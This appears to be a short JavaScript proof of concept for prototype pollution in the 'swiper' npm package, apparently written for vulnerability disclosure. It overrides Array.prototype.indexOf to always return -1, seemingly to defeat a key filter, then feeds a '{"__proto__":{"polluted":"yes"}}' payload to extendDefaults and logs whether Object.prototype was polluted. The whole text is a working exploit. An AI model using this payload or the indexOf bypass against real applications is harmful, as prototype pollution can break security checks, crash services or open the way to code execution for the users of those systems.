var swiper = require('swiper');
Array.prototype.indexOf = () => -1;        
let obj = {};
var malicious_payload = '{"__proto__":{"polluted":"yes"}}';
console.log({}.polluted);
swiper.default.extendDefaults(JSON.parse(malicious_payload));
console.log({}.polluted);